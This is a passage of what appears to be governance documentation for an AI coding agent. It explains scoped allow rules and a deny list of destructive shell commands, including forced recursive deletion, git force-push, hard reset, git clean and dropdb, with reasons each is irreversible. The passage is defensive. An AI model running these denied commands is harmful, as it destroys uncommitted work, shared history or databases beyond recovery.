| `Bash(export *)` | Sets shell environment variables for the current session. Needed to set `FLASK_APP`, `CONDUIT_SECRET` etc. Cannot persist beyond the session. |
| `Bash(mkdir -p .claude/*)` | Creates audit and session directories inside `.claude/`. The `-p` flag and path restriction prevent creating directories outside the project's governance area. |
| `Bash(chmod +x .claude/hooks/*)` | Makes hook scripts executable. Scoped to `.claude/hooks/` only — cannot `chmod` arbitrary files. |
| `Bash(bash .claude/hooks/*)` | Allows running hook scripts directly for testing and smoke-testing during governance setup. Scoped to `.claude/hooks/` only. |
| `Bash(truncate *)` | Truncates audit log files (e.g., to rotate logs). Without this, audit logs grow indefinitely with no way to clean them. |

**Deny rules — reasoning:**

| Rule | What it prevents | Why it's irreversible |
|------|-----------------|----------------------|
| `Bash(rm -rf *)` | Recursive forced deletion of files and directories | Files deleted with `-rf` bypass the Trash and cannot be recovered without a backup. Even a temporary directory deletion can remove work-in-progress not yet committed. |
| `Bash(git push --force *)` | Overwrites remote branch history | Force-push replaces the remote ref; any commits not present locally are permanently lost from the remote. Other developers who have fetched the old history will have a divergent state. |
| `Bash(git push -f *)` | Same as above (short flag form) | `-f` is the shorthand for `--force`. Both forms must be denied; omitting either creates a bypass. |
| `Bash(git reset --hard *)` | Discards all uncommitted changes in the working tree and index | `--hard` moves HEAD and overwrites both the index and working tree. Uncommitted work — potentially hours of changes — is gone with no recovery path. |
| `Bash(git clean -f *)` | Deletes all untracked files | `-f` (force) is required by git to prevent accidental deletion. Untracked files are by definition not in git history and cannot be recovered once deleted. |
| `Bash(dropdb *)` | Drops an entire PostgreSQL database | `dropdb` is immediate and irreversible. On a development machine this would destroy `dev.db`-equivalent data; on a misconfigured session pointing at a staging database, it would be a production incident. |

**What is not in the deny list (intentional):**

`git push` (without `--force`) is not denied — pushing is a necessary and reversible operation (you can push a revert). `git commit` is not denied — commits can be undone. `pip install` with a package name (not `-r`) is not on the allow list either, meaning it requires manual approval — a middle ground between allow and deny for operations with moderate risk.
